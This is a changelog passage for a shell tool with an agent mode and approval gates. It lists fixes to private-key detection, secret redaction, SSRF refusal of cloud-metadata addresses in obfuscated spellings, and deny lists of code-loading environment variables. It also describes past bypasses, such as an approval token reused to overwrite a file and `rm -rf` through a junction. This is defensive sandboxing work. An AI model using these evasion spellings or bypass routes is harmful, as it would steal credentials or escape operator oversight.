- A marker written as short octal (`\55`), `\u{2d}` or form-encoded `+` is decoded by the key scan. Hex, base32, ascii85 and rot13 text of a key remain known limits.
- Redaction: a YAML block scalar after an anchor or tag, `sshpass -p` with an escaped quote, and `redis-cli -a` are redacted; `${PW}` in URL credentials is kept.
- A refused or unapproved `ish -b` command is no longer audited as `write_local allow` for its redirection targets; the entry is written when the file is opened.

### POSIX subset (round 67c)

- `ish -b` expands a tilde prefix as bash does outside POSIX mode: after `export` (`export P=~/b`, `export PATH=~/bin:$PATH`), in a word that looks like an assignment even as an argument (`echo a=~`), after a `:` in an assignment value, and at the start of the operand of `${x:-w}`, `${x:=w}` and `${x:+w}`. `~+` is `$PWD`, `~-` is `$OLDPWD`, and `~name` is that user's home directory (the current user's `$HOME`, or on Unix another user's from `/etc/passwd`); an unknown name, and on Windows any other user, stays literal as in bash. On Windows `$HOME` is now written with `/` separators, as `$PWD` is, and `~` and `~/x` follow it, so `~` is exactly `$HOME` (`[ ~ = "$HOME" ]` holds and `${P#"$HOME"}` strips) whether HOME is set with backslashes or falls back to the profile directory. A child program still gets the environment's own `HOME` unless the script assigns it.
- A pipeline whose first stage is a builtin or a `for` loop expands that stage's words before the later stages open their `>` files, so `echo * | cat > o` and `for f in *; do echo $f; done | sort > o` no longer list `o` (bash: 0 of 40 and 2 of 40 runs); a program as first stage, a loop body that runs a program, and a word with a command substitution still see the file (bash: 40 of 40, 40 of 40, 33 of 40). In agent mode a later stage that runs a program still opens its files only after the approval gate.
- Redirections are performed left to right, and a `<` file is read after the `>` files before it are truncated: `sort < f > f`, `tr a b < f > f` and `tee f < f` leave `f` empty, `cat > a < nonexist` truncates `a` and then fails, `cat < nonexist > a` does not create `a`, and `cat < f >> f` is `cat: -: input file is output file` with status 1.
- `grep` refuses an input that is also its output (`grep: f: input file is also the output`, status 2), except under `-c`, `-q`, `-l`, `-L` and `-m1`, as GNU grep does.
- A redirected loop, group or `if` writes its file as each inner command ends, so a command inside it that reads the file sees the earlier output (`for f in build/*; do echo "$(basename $f) $(wc -c < $f)"; done > build/manifest.txt` lists the manifest with its size so far).
- A loop or group that feeds `head -n N`, `head -c N`, `sed Nq`, `grep -m N` or `grep -q` stops once it has written more than a pipe holds and the reader has what it takes, so `while true; do echo y; done | head -3` ends; under `set -o pipefail` its status is 141. When `--timeout` ends a pipeline, a stage before the last no longer flushes its buffered output to stdout (it had dumped 1.2 MB of `y`).
- `printf` counts width and precision in bytes as bash does (`%5s` of `é` pads with 3 spaces, `%.1s` and `%c` write the first byte); `head -c N` takes exactly N bytes from a pipe; the last of `grep -H` and `-h` wins; `grep 'a\'` is `grep: Trailing backslash` (status 2); `cut -f1 -c1` is `cut: only one list may be specified`; `[ a -eq 1 ]` names `[` in its error; `tee` names itself in its errors; `shift` past the arguments prints nothing.
- AGENTS.md lists the constructs `ish -b` refuses before running (`&>>`, `>|`, `>&-`, `set -C`, `${x::2}`, `read -a`, `read -t`, `$!`, `$-`, `PIPESTATUS`, `exec < f`, `[[ ]]`, `( )`, `&`, `readonly`, `x=(1 2)` and others) and what is left different from bash.
### Data tasks (round 67b)

- **Fixed:** `from_yaml` and `open` read a flow mapping that is a sequence item as a block mapping with a garbage key: `- {a: 1}` was `{"{a": "1}"}`, with no error. A flow collection (`{a: 1}`, `[1, 2]`) now works as a sequence item, a mapping value, nested, over several lines (the lines are joined), with a `# comment` after any item, with quoted keys and values, empty (`{}`, `[]`) and with a trailing comma. A flow collection that is not well formed or never closes, and a quoted scalar that is not closed or has text after its closing quote (`a: "abc`), is an error, not text. `a: - b` is an error, as in PyYAML. A tab after the `:` separates the value (`a:\t1` is `{a: 1}`; PyYAML refuses it). On a corpus of 553 documents (153 hand-written, 400 generated flow and block mixes) compared with PyYAML 6: 319 equal before and 505 after; 34 differed silently before and 4 after (YAML 1.1 against 1.2 numbers: `1e3`, `0o17`, `1_000`, `12:30`, which IronShell reads as YAML 1.2 does); the rest are named errors for what the subset leaves out (anchors, aliases, tags, block scalars, multi-line plain scalars, `? key`, `{a}` with no value, a repeated key).
- **Changed:** a `SOURCE_DATE_EPOCH` that is set but is not a non-negative decimal integer (`abc`, `-5`, empty, `1.5`, `0x10`, past 2^64-1) makes `tar_create`, `zip_create` and `zip_add` fail with E_BAD_ARG naming the variable and its value, as the reproducible-builds specification asks; it used to be ignored, so an archive meant to be reproducible got the real file times. GNU tar 1.35 does not read `SOURCE_DATE_EPOCH` at all, so it has no rule for an invalid value to follow. A zip entry carries a `SOURCE_DATE_EPOCH` past 2107-12-31 23:59:58 (the last time a zip can hold) as that time, not as 1980-01-01; a tar keeps the number as given. A file time outside 1980 to 2107 is still stored as 1980-01-01.
- `zip_extract` restores each file's stored modification time (UTC), as `tar_extract` does. Directories get the time of extraction.
- AGENTS.md documents the AECON `@nest col` directive, which the encoder emits for a record-valued column (`a.x` with `@nest a` reads as the field `x` of the record `a`). It was the only directive the encoder and decoder know that the file left out. A record key that holds a dot reads back nested, and this is now stated.
- **Changed:** `semver_parse` returns a major, minor, patch or numeric prerelease identifier above 9223372036854775807 as a String of its digits; it was a negative Int (the u64 cast wrapped). Numbers up to 18446744073709551615 are accepted, and `semver_compare` and `semver_sort` order them correctly. `semver_bump` of a number at 18446744073709551615 is E_BAD_VALUE ("cannot be raised"); it panicked in a debug build and wrapped to 0 in a release build. An empty prerelease id in `semver_bump` is E_BAD_ARG; it was read as no id.

### Release engineering (round 66b)

- `tar_create` stores a link (a symbolic link, or a Windows junction) whose target is inside the archived folder with a target relative to the link's own folder (`a`, `../a/deep`). It stored the absolute path of the build machine, which leaked the path and user name and made `tar_extract` refuse the archive (E_POLICY_DENY). A link whose target is outside the folder is still skipped and named on stderr, never stored. A link named itself as a member is stored as what it points to.
- `tar_extract` reads a symbolic link target against the link's folder: `../a/deep` held by `t/b/up` stays inside the destination and is accepted; a target that climbs out of the archive or is absolute is still E_POLICY_DENY. Where the session may not create symbolic links (Windows without the privilege) it makes the link as a junction or a copy and says so on stderr, instead of failing or skipping it.
- `zip_create` and `zip_add` store each file's modification time (UTC, to 2 seconds) instead of 1980-01-01. `SOURCE_DATE_EPOCH`, when set, is every entry's time in a zip and in a tar, so the same tree gives the same archive.
- New `semver_parse`, `semver_valid`, `semver_compare`, `semver_sort` and `semver_bump` (semver 2.0.0, in-process): precedence puts a prerelease below its release, compares numeric identifiers as numbers and ignores build metadata; a leading `v` is accepted. `semver_sort` refuses an entry that is not a version (E_BAD_ARG, naming it) rather than moving or dropping it. `git_tags({sort: "semver"})` returns tags in version order, with tags that are not versions last.
- New `git_tag(name, {message, ref})` creates a lightweight or annotated tag and returns `{name, ref, annotated}`. It is an Exec effect like `git_commit` (approval in agent mode), refused in a transaction, and not journaled. `git_tags({details: true})` returns `{name, ref, date, annotated}`.
- `git_log` takes `range` (`"v1.1.0..HEAD"`), `since` and `body: true` (the message after the subject, so a BREAKING CHANGE footer is visible). With a range or since and no `n`, it returns up to 10000 commits instead of 10. A range or ref starting with `-` is E_BAD_ARG, and git reads the range after `--end-of-options`.
- `crypto_hash` and `crypto_hash_file` take a trailing `{encoding: "hex" | "base64" | "sri"}`; `sri` gives `sha384-<base64>` for a Subresource Integrity attribute. New `hex_to_base64(hex)` converts a digest (`crypto_base64_encode(crypto_hex_decode(x))` still refuses binary bytes).
- **Changed:** the network policy. Loopback (`127.0.0.0/8`, `::1`, `localhost`) and the private ranges are allowed in human mode, so `web_download` and `http_get` reach a local mirror or test server. In agent mode they are E_POLICY_DENY unless the operator lists that exact host, or `host:port`, in `IRONSHELL_NET_ALLOW` (a `*`, another host or another port does not admit it). Link-local and cloud-metadata addresses and names, and unroutable addresses, are refused in every mode. A public host may not redirect a request onto an internal address in any mode. `IRONSHELL_NET_ALLOW` entries may carry a port. The refusal hint says all of this; it used to say that `IRONSHELL_NET_ALLOW` could not help.
- The model API server (`aimodel`) is not covered by that change: a download it makes for a client, and each redirect hop, still refuses loopback and private addresses in every mode, whatever `IRONSHELL_NET_ALLOW` lists, because the client is not the operator of the machine. `ish agent serve` runs in agent mode unless the operator sets `IRONSHELL_MODE`, so its calls keep the agent-mode rule.
- A `--timeout` that stops a `web_download` or `web_curl` names the run's timeout (`the run's --timeout of 3 s expired`), not the 45 s the builtin allows itself.

### Security

- Base64 of a private key is a key. The content check finds the base64 of `-----BEGIN ` (`LS0tLS1CRUdJTi`, `tLS0tLUJFR0lO`, `0tLS0tQkVHSU4`), decodes the next 512 characters (standard or URL-safe, line breaks and JSON `\/` skipped) and refuses the file when they hold a key marker and a body, so a Kubernetes Secret's `tls.key`, a `.env` blob or a bare base64 file is refused like a key file. Agent-mode output redacts such a run as `[REDACTED]`.
- `base64_decode`, `hex_decode`, `url_decode`, `web_decode_url` and `crypto_decrypt` fail with E_POLICY_DENY in agent mode when the text they produce holds a private key, by the rule `gzip_read` and `open` of a `.gz` already used. `open(f).data["tls.key"] | base64_decode | replace("-", "_")` no longer prints the key.
- The escape view of the key check also decodes octal `\NNN`, `\UXXXXXXXX`, HTML numeric and named entities, `<br>` and percent-encoding, and drops zero-width characters (U+200B-U+200D, U+FEFF, U+2060). UTF-16 files, with or without a BOM, are scanned and refused like UTF-8 ones; `cat` of UTF-16 text with no BOM now fails with an error that names UTF-16 (a BOM file already did).
- A JSON Web Key with a private member (`d`, `p`, `q`, `dp`, `dq`, `qi`, `k`) is a private key: its file is refused, and the members and the `oth` entries' `d`, `r`, `t` are redacted in agent output.
- Redaction also covers YAML block scalars (`|`, `>`, `|-`) and TOML multi-line strings under a secret name, `redis://:pw@host` (an empty user) and `sshpass -p pw`. A value that is a single word under a name ending in `type` (`token_type = "Identifier"`) and a variable reference (`"${DB_PASSWORD}"`) are no longer redacted; `${DB_PASSWORD}` no longer prints as `"[REDACTED]}"`.
- `touch` at the journal limit (`IRONSHELL_JOURNAL_MAX_ENTRIES`) prints the E_BUDGET_EXCEEDED message, not `No such file or directory`.
- Known limits: a key composed at run time (`printf`) or split by an XML comment, and base64 inside base64, are not found by the content check.
- A private key written with escapes or split into joined string literals is refused. The content check also reads a normalized view of each 64 KiB chunk: JSON, YAML and C escapes (`\n \r \t \/ \\ \uXXXX \xHH`) are decoded in two passes (so `\\n` is a line break), then adjacent string literals are joined across `" + "`, `","`, `", "` and `"` plus a line break plus `"` (after a run of five dashes a comma or line break between items becomes a line break, so an array of lines keeps its lines). The marker rule is the same, except that a decoded line break before the marker does not make it a line start. The overlap between chunks grew from 512 to 2048 bytes so an escape that straddles a boundary is decoded whole. Forms now refused: `\u000a`, `\u000d`, `\/`, `\u002d`, `\u0050`, `\\n`, YAML `\x20` and `\x0a`, a BEGIN marker split across array items, and `"-----BEGIN PRIVATE " + "KEY-----\nBODY"`. Source that quotes the marker followed by code is still not a key. A key written by `echo ... > k; echo BODY >> k` is a plain PEM file and was already refused on read.
- Redaction reads every part of a code value under a secret name. Triple-quoted strings, list and array elements, template literal parts (`${a}Zk3p...`), format macro and f-string literals (`format!("{}-Zk3p...", x)`), both sides of a `%`, and each side of a `+` are judged; a `+` chain is judged as one literal (`"Zk3p9Q" + "w2Lm..."`), and one that holds a secret is replaced whole by one `"[REDACTED]"`. The lines of `tests/round62`-`65` that must stay readable still do.
- `--timeout` and the memory limit now reach `ish -b` loops, YAML and `ish -b` strings. `while` and `for` iterations and each simple command check the run's deadline and stop with E_BUDGET_EXCEEDED (exit 69, as for a program the deadline killed). `from_yaml_all` and `open` of a YAML stream were quadratic (each document was padded with a newline per earlier line to keep line numbers); they now parse with a line offset, 20,000 documents take 0.3 s instead of 51 s, the parse checks the deadline, and a stream of more than 100,000 documents is E_BUDGET_EXCEEDED. A variable or an expanded word of `ish -b` over 8 MB (the language's String cap) is E_BUDGET_EXCEEDED and ends the run, so `x=$x$x` cannot build 16 GiB. The `ish -b` shell does not feed the `--memory-limit` accounting; the 8 MB cap bounds each value, not the total.
- The journal and the audit log have per-run budgets. A run records at most 10,000 journal steps (`IRONSHELL_JOURNAL_MAX_ENTRIES`, 0 = no limit); past that a journaled write fails with E_BUDGET_EXCEEDED and the write is not made (an `ish -b` run ends). A run that writes more than 100,000 audit lines (`IRONSHELL_AUDIT_MAX_ENTRIES`, 0 = no limit) is stopped with E_BUDGET_EXCEEDED at its next check; the log never drops a line to stay under the limit.
- The audit entry of an approved or refused exec lists its `argv` and its `redirections`, redacted.
- **Changed:** the approval token of an `ish -b` external command with a `<` redirection binds the content of the source file (by the rule for a file named in the words: a hash inside the workspace, size and modification time outside). A command without `<` keeps its token. The working directory is not bound: a token stays valid from any directory, and a program that reads files it is not told about still reads whatever its directory holds.

- A private key stored as a list of lines is refused. The content check let a marker count only when 8 body characters followed its line break; in a notebook cell (`"source": ["-----BEGIN ...\n", "BODY\n", ...]`), a JSON, YAML or TOML array, or a `.env` with one quoted line per variable, a `",` plus white space and a quote, or a YAML `- ` and indent, stands between them. It now skips up to 16 bytes of string and list delimiters (quotes, commas, white space, newlines, `- `, `+`, and a `NAME=` of a `.env` line) and then wants 8 base64 characters that end the element. A marker whose own string is followed by code (`"...")`, `;`) or by prose, and a constant followed by another constant with a space around the `=`, is still not a key. `cat(...) | regex_find(...)`, `replace` and `from_json(...) | slice` on such a file now fail with E_POLICY_DENY at the read, as plain `cat` already did.
- Redaction reads secret string literals inside a code value. Under a secret name, an unquoted value that is code (`os.getenv(`, `get_pw()`, `foo(bar)`) no longer hides every quoted literal after it on the line: a literal of 8 or more characters with no white space, a mix of letters and digits or of case with a capital after the first letter, and not an environment variable name (`API_KEY`), path or word list (`Content-Type`), is redacted. `secret = os.getenv("S", "Zk3p...")`, `password = get_pw() or "..."`, `x if y else "..."`, `f"..."` and `password => "..."` print `[REDACTED]` for the literal and keep the code. `os.environ['K']`, `getenv("K")`, `input()` and `process.env.K` are unchanged.
- A value is code only when it is one. A call has no word right after its first closing bracket and, when its name is a single word, no digit in it, so `hunter2(LEAK12)` and `pa(ss)wordLEAK13` are literals and are redacted. A dotted path is code when its first name is one that code reads values from (`os`, `process`, `env`, `self`, `this`, `config`, `settings`, `request`, `std`, `System`, `Environment`, `secrets`, `args`, `params`, ...); `abc.def.ghi` and `abcd.efgh.ijkl.mnop` are literals. **Changed:** `token = a.b.c` is redacted now, as `a` is no such name.
- Redaction also covers `curl -u user:pass` and `--user`, `docker login -p x` and `podman login -p x`, `mysql -pSECRET` (no space, as mysql reads it; also `mysqldump` and the others), PowerShell `Set-Item env:NAME x` (and `-Path ... -Value`), a YAML `!!str` tag before a value, `password => "x"` and `:=`.
- **Changed:** the approval token of an `ish -b` external command binds its redirections. `env printf x` and `env printf x > victim.cfg` shared one token, so approving the first let the second overwrite a file. Each `>`, `>>`, `2>` and `&>` target and each `<` source is now bound, with its mode, as an absolute path (`./a.txt` and `a.txt` are one). A command with no redirection to a file keeps its earlier token; a token an operator approved for a redirected command (a redirection to `/dev/null` is not bound) is asked for again.
- A private key is found anywhere in a file, not only in its first 8 KiB: the content check reads the whole file (up to 256 MiB; a larger file is judged by its first 256 MiB) in 64 KiB chunks with a byte search and a 512-byte overlap, so a marker split across two chunks is seen. A key behind a long certificate chain is refused by `cat`, `file.read`, `open`, `head`, `tail`, `grep` and the `ish -b` tools, and `search_code` and `grep -r` skip it.
- The key check also matches a BEGIN marker in the middle of a line when a line break follows it, real or written as a backslash and `n` as a service-account JSON file writes it, and then the body. `open("sa.json").private_key | lines` no longer shows the body. Source that quotes the marker (a quote follows it) is still not a key. An array element that holds a BEGIN marker anywhere in it starts a redacted key block.
- Approval tokens of `ish -b` external commands keep argv boundaries. The command text joined the words with spaces, so `env printf '[%s]' 'a b'` and `env printf '[%s]' a b` (and `git -C 'x y'` and `git -C x y`) had one token. When a word is empty or holds white space, the words are bound as a list, so each form has its own token. **Changed:** a token an operator approved earlier for such a command no longer matches and is asked for again; a command whose words have no white space keeps its token.
- Redaction reads more text forms: a YAML env list (`- name: DB_PASSWORD` then `value: x` on the next line at the same or a deeper indent, and the `{name: K, value: v}` flow form), PowerShell `$env:NAME = v`, Dockerfile `ENV NAME v`, and the flags `--password x`, `--password=x`, `--token x` and `--api-key x`. `-p x` is not redacted: the letter is a port or a path as often as a password. A flag followed by a prose word (`use --token to ...`), an all-capitals placeholder, a variable or a flag that names a file, path or limit (`--password-file`, `--token-ttl`) is left.
- Code that reads a secret is no longer garbled: `api_key = os.environ['API_KEY']`, `password = input(...)`, `token = request.headers[...]`, `let apiKey = process.env.API_KEY;` keep their text. An unquoted value is code when it starts with `$` (`$VAR`, `${VAR}`), is an identifier path followed by `(` or `[` (`getenv(`, `os.environ[`, `ENV[`), or is a dotted identifier path (`os.environ`); a quoted value and any other unquoted value (`API_KEY=abc123def456`, as a `.env` file writes it) is still a literal and is redacted.
- A name/value pair record and its JSON text judge the value as a `name: value` line does: a number under a count-like name (`{name: "token_count", value: 5}`) and a value under the six-character floor (`secret_santa` / `Alice`) stay, and a name whose last word is `policy`, `name` or `header` (`password_policy`, `secret_name`, `api_key_header`) is no secret name. `password: required`, `password: <your-password>`, `password: ********` and the state words `strong`, `optional`, `unset`, `hidden` and similar stay; `changeme` is a real password and is still redacted.
- Agents cannot set `LOCALE_ARCHIVE`.
- Agent-mode redaction reads CSV and TSV text. When the first line is a header of two or more columns with a secret name (`password`, `api_token`, `pin`, ...) and every later record has the same field count, the cells of those columns print `[REDACTED]`, keeping the column count and each cell's quoting. `to_csv(...)`, `cat("c.csv")` and a file read printed `password,user` / `hunter2,u` before; `open("c.csv")` was already redacted. Text that is not that shape (a field-count mismatch, a header with no secret name, JSON, prose) is left alone. A line taken out of the file alone has no header and is not redacted (round 63 redacts an Array of lines that includes the header).
- The text form `key=value` / `key: value` asks the rule that record keys use (`is_secret_name`), so `session`, `jwt`, `pw`, `otp`, `pin`, `session_id`, `sid`, `csrf` and every other name that hides a record field hide the same text (`session: abc123def456` in a YAML file read with `cat`). The same qualifier segments clear a name; a value under 6 characters (4 under `pin` and `otp`) is a placeholder; a number under a count name and a short word under `auth` or `session` (`session: active`) stay.
- `x-amz-signature` is a secret name (`x-amz-security-token` and `x-amz-credential` already were) as a Record key, a header line and a `name=value` pair outside a URL. A `Digest username=..., response="..."` list is redacted anywhere in text, not only after `Authorization:`, as is a line holding only `response=` or `cnonce=` with a 16-character value.
- Secret names are matched after folding look-alikes: fullwidth forms, Cyrillic and Greek letters drawn like Latin ones (`pаssword` with a Cyrillic а, `ｐａｓｓｗｏｒｄ`), zero-width characters, and the digits and `@` that stand for letters (`passw0rd`, `s3ssion`, `p@ssword`), for the match only. Ordinary names with digits (`user1`, `s3_bucket`, `h264_codec`) are unchanged. The qualifier segments `expiry`, `expires`, `expiration`, `seconds`, `secs`, `minutes` and `age` clear a whole-word name, so `jwt_expiry_seconds` is not redacted.
- `scp_upload`, `scp_download` and `net_connect` refuse a metadata host in every spelling with E_POLICY_DENY: the hexadecimal (`0xa9fea9fe`), octal (`0251.0376.0251.0376`), single-number (`2852039166`) and shortened IPv4 forms, a trailing dot (`169.254.169.254.`), and `100.100.100.200` (Alibaba Cloud's metadata service); they needed approval before, and `net_connect` failed with E_BAD_ARG. The host is parsed as a URL parser would, and `fd00:ec2::254` is refused too. The HTTP SSRF policy already refused those ranges.
- Agents cannot set `COREHOST_*`, `DOCKER_*`, `MAGICK_*`, `LUA_INIT*`, `ZSH_ENV`, `BASH_XTRACEFD`, `GZIP`, `XZ_OPT`, `XZ_DEFAULTS`, `ZIPOPT`, `UNZIP`, `BZIP2`, `TEXMFCNF`, `FONTCONFIG_FILE`, `FONTCONFIG_PATH`, `TZDIR`, `ICU_DATA`, `MSYS`, `CYGWIN`, `BAT_PAGER`, `MANPATH`, `HGEDITOR`, `SVN_EDITOR`, `LS_OPTIONS`, `GOBIN`, `SystemDrive`, `ProgramFiles`, `ProgramW6432` or `ALLUSERSPROFILE`. `TZ` may not be set to a path (a leading `:` or `/`, `..` or a backslash; a zone name such as `America/New_York` is fine), nor `TERM` to a value with a path separator or `..`.
- `whoami()` on Windows asks the operating system for the account (`GetUserNameW`), as on Unix; `set_env("USERNAME", "root")` no longer changes its answer.
- The audit entry of `set_env`, `env_set` and `env_unset` records the variable name as the resource, never the value; it read `<2 arguments>` before.
- `rmdir(d)` without `recursive` on a directory `fs_tempdir()` made skips the approval gate, as `rmdir(d, true)` does; any other directory still needs approval.
- In agent mode a file whose content is a private key is not read, whatever its name. The first 8 KiB is judged: a line that begins `-----BEGIN ... PRIVATE KEY-----` (PEM, OpenSSH, encrypted, PGP block) or `PuTTY-User-Key-File-`. The refusal is E_POLICY_DENY, as the `*.pem` name block gives, and it applies to `cat`, `file.read`, `open`, `head`, `tail`, `grep`, `read_text` and every other reading builtin through the read jail, and to the `ish -b` tools `cat`, `head`, `tail`, `grep`, `sed`, `cut`, `sort`, `uniq`, `tr` and a `< file` redirection. `search_code` and `grep -r` skip such a file. Listing, `fs_stat`, `crypto_hash_file`, `wc` and archive builtins are not refused; a file extracted from an archive is refused when read. A certificate (`BEGIN CERTIFICATE`) and a public key are not private keys. `IRONSHELL_SECRETS=allow` and the permissive policy lift it, as for the clipboard. Redaction hid only the BEGIN line of a key, so `cat("id_rsa") | lines`, `sed -n 2,3p k.txt` and `grep` printed its body.
- The names `id_rsa`, `id_dsa`, `id_ecdsa`, `id_ed25519`, `*.p8` and `*.ppk` are blocked by name beside `*.pem`, `*.key`, `*.p12` and `*.pfx`.
- An Array of Strings that are the lines of one text is also redacted as that text: a private key block that opens in one element and ends in another is replaced element by element, and the header of a CSV in the array hides the secret cells of its later lines (`cat("c.csv") | lines`). A line taken alone (`tail -n1 c.csv`) still has no header to judge by.
- `key=value` text is redacted after a `:` or any other separator: `./.env:2:DB_PASSWORD=x` (the shape `search_code` and `grep -n` return), `x:DB_PASSWORD=x`, `f.py:3:token=abcdef123456` printed raw. A match whose name is no secret is searched again from its value; the re-search is bounded.
- A record that is a name/value pair hides the value when the name is a secret name: `{name: "DB_PASSWORD", value: ...}`, `{Name, Value}`, `{key: "api_key", value}`, `val`, `secret` and `data` fields, and the JSON text of such an object in either member order. A pair whose name is no secret keeps its value.
- `set_env` refuses a `LANG`, `LANGUAGE` or `LC_*` value that holds `/`, a backslash or `..`; the C library loads locale data from a path value.
- `session: <value>` text is redacted for any value of 6 characters or more, letters only included; a state word (`active`, `expired`, `closed`, `none`, ...) and a path stay. `session_export: C:/x is outside the workspace` no longer prints `[REDACTED]` for the path.
- `pwd=/home/me` and `OLDPWD=../up` are no secret: under the names `pwd` and `oldpwd` a value that is a path is kept, as `echo pwd=/x` printed `pwd=[REDACTED]`. `pwd=hunter2hunter` is still redacted.
- Agents cannot set `GCM_*`, `COMPOSE_*`, `PRE_COMMIT_*`, `PACKER_*`, `TRIVY_*`, `GITHUB_API_URL`, `GITHUB_SERVER_URL`, `GITHUB_GRAPHQL_URL`, `FCEDIT`, `MOZ_PLUGIN_PATH`, or any name ending `_PLUGIN_PATH`, `_PLUGIN_DIR` or `_API_URL`.
- `rmdir(d + "/", true)` of a directory `fs_tempdir()` made skips the approval gate, as `rmdir(d, true)` does. The Agent API redacts the code it echoes in `metadata.code_executed` and `code_attempted`.
- `NODE_ENV`, `LAST_RC`, `EXIT_RC`, `EXITRC`, `LASTRC` and run-control names ending in `_RC` after a status word (`LAST`, `EXIT`, `RET`, `RETURN`, `PREV`, `CMD`, `CHILD`, `STEP`, `TEST`, `BUILD`, `SCRIPT`, `PIPE`, `PROC`, `JOB`) are no longer refused by `set_env`. `NPM_CONFIG_*`, `APP_ADDOPTS`, `NPMRC` and other `_RC` names stay refused, and the refusal now says the variable is set outside the agent, in the environment `ish` starts with.

- Agent-mode redaction covers header-style secrets. A Record key `authorization`, `cookie`, `set-cookie`, `x-api-key`, `bearer`, `pass`, `pwd`, `db_pass` or `DB_PWD` prints `[REDACTED]`, and the text `Authorization: Bearer ...`, `Authorization: Basic ...`, `Cookie: k=v` and `Set-Cookie: ...` is redacted (the scheme stays). A secret field name is read case-insensitively with `-` and `_` alike, and `authorization`, `cookie`, `bearer`, `pass` and `pwd` match as whole words (split on `_`, `-`, `.` and camelCase), so `passage`, `compass` and `bypass_cache` are not redacted; a number under `cookie_count` or `pass_len` stays visible.
- Every web builtin (`web.fetch`, `http.get`, `http.post`, `http.download`, `web_headers`, `web_json_get`, `wget_download`, workflow HTTP steps, and the rest that take a URL) refuses a URL that is not an absolute http(s) URL (E_BAD_ARG) and a URL naming this machine or an internal address written out (E_POLICY_DENY) before the approval gate, so no token is issued for a call that fails after approval. `localhost.` and every `*.localhost` name count as this machine (RFC 6761). A name that resolves to an internal address says so and states that no approval lifts it.
- `rmdir` of a non-empty directory without `recursive` fails with E_BAD_STATE before the approval gate, as the removal would fail after it.
- Agents cannot set `KUBECTL_*`, `KUBE_EDITOR`, `KUBECACHEDIR`, `EXINIT`, `VIMINIT`, `HGRCPATH`, `GCC_EXEC_PREFIX`, `CPP`, `LD`, `LIBRARY_PATH`, `CPATH`, `C_INCLUDE_PATH`, `CPLUS_INCLUDE_PATH`, `LESSKEY`, `NETRC`, `MANOPT`, `SYSTEMD_PAGER` or `OLLAMA_*`.
- In agent mode `print(...)` and `dbg(...)` redact secrets as the result printer does (also under `--deterministic`) and count them in the stderr note; before, `print(file.read(".env"))` wrote the raw values and `dbg` wrote them to stderr.
- The extra Record of `error(msg, {...})` is redacted by field name in the error JSON (`{token: "abc"}`); a caught error still gives the script its fields.
- Redaction by field name covers a secret-named field that holds an array, a record or a number (`{password: ["x"], token: 99999}`); bools, null and empty strings print as themselves, and a count under a name with `tokens` (`full_tokens`) is kept. The audit log's `redact_json` follows the same rules.
- An approval token for a network builtin (`gh.pr()`) binds the process's `set_env` changes, as the token of `sh` does, so an approved call cannot be redirected by a later `set_env`.
- Agents cannot set `GH_*`, `MISE_*`, `ASDF_*`, `DIRENV_*`, `VIRTUALENV_*`, `PIPENV_*`, `PHP_*`, `TAR_OPTIONS`, `RSYNC_RSH`, `ELECTRON_RUN_AS_NODE`, `R_HOME`, `MAVEN_ARGS`, `GREP_OPTIONS`, `FZF_DEFAULT_COMMAND` or `ProgramData` (E_POLICY_DENY).
- In agent mode `http_get` of this machine by name or of an internal address written out (`localhost`, `127.0.0.1`, `[::1]`, `10.0.0.5`) is E_POLICY_DENY before the approval gate, so no token is issued; no approval lifts it, and only an operator entry in `IRONSHELL_NET_ALLOW` naming that exact host (round 66) admits it.
- `rmdir` of a path that does not exist (E_NOT_FOUND) or is a file (E_BAD_ARG) and `file_move` of a path onto itself (E_BAD_VALUE) fail before the approval gate; they issued a token for a call that could not succeed.
- `file_move("d1", "d1/sub/d1")` says a directory cannot be moved into itself; the hint was "file_move takes String".
- `tar_extract` refuses any link entry in a .tar.bz2/.xz/.zst archive (extracted by the system tar, whose link targets ish cannot check), and refuses outright when the tool's verbose listing fails; `--explain` agrees. A failed extraction removes what it created. Entry names with a component over 255 characters are refused up front.
- `tar_create`, `zip_create` and `zip_add` skip the workspace's `.ironshell` state folder (journal and audit log) unless it is named as a member.
- `rm` removes a symlink or junction that sits inside the workspace without following it; `rmdir(link, true)` stays refused; `rm` refuses a trailing separator; removing a dangling link or a link out of the workspace is recorded as irreversible, and the approval request says so.
- Reading `x.txt:stream` is refused on Windows as writing it is, and `--explain` judges an exec builtin's path arguments (`db.sqlite_exec` on a database outside the workspace is deny), as the run does.
- `ish -b` runs `rm` (`-r`, `-R`, `-f`) and `rmdir` in process under the workspace jail: a link is removed, never followed, and `rm -rf jx/` can no longer delete through a junction what lies outside the workspace (a GNU `rm` on PATH did, outside agent mode). Under the jail an `rm` flag the subset lacks is refused (status 2), not handed to a PATH program; AGENTS.md says that other external programs are not confined outside agent mode.
- A zip holding a symlink entry is refused (E_POLICY_DENY) and `archive_test` is false for it; `tar_create` and `zip_create` skip a link that leads out of the archived folder and name it on stderr.
- `--explain` judges every `tar_create`/`zip_create` member as a path the run reads, and reports `rm` of a name ending in a separator, `.` or `..` as refused.
- `--explain -b` judges `rm` and `rmdir` as the run does: each operand is a delete judged by the workspace jail (deny outside, approval inside), not an exec that is approved.
- Agent-mode redaction recognises a bare `sk-` key (also `sk-proj-`, `sk-ant-`) and a PEM private key with no END line, and redacts error messages, hints and fields too; the stderr note counts each secret and is printed under `--deterministic`, for errors and for `ish -b` output. AGENTS.md says redaction is a best-effort text filter, not a security boundary.
- A recursive delete's approval request counts the files and folders under the tree (without following links, capped at 10000) instead of reporting one file; the hint and AGENTS.md say a token approves that exact action on that exact target in every later run until removed.
- `str.repeat`, `repeat`, `pad_left`, `pad_right` and `join` refuse a result over the 8 MB string cap before building it, as `+` does.
- Agent mode can no longer `set_env` another group of variables that steer the programs an approved command runs (PSModulePath, Java, Ruby, Perl, compiler and temp-folder variables among them), and an `sh`/exec approval token is bound to the `set_env` changes made in that process and to the content of any workspace file the command names.
- zip_extract and tar_extract refuse more than 1 GiB uncompressed, 100000 entries, or a zip entry over 100 MB that expands more than 1000:1 (E_BUDGET_EXCEEDED, partial output removed); IRONSHELL_EXTRACT_MAX_BYTES and IRONSHELL_EXTRACT_MAX_ENTRIES raise the first two.
- `--timeout` stops archive listing, extraction and zip creation, glob and directory walks.
- Text read from files (file.read, open, the from_* parsers, lines) and copies of Arrays and Records are charged to the memory budget before they are built, so a large CSV or `a = [a, a]` raises E_BUDGET_EXCEEDED instead of aborting the process.
- In `ish -b --agent`, variables given to an external command by a prefix assignment (`FOO=1 cmd`) or `export` are part of its approval token, so an approval no longer covers the same command with other variables.
- Agents can no longer set `DOTNET_*`, `COMPlus_*`, `CORECLR_*`, `COR_*`, `windir`, `__COMPAT_LAYER`, `NUGET_PACKAGES` or `PSDefaultParameterValues` (set_env, export or a prefix assignment), which load code into .NET programs and pwsh.
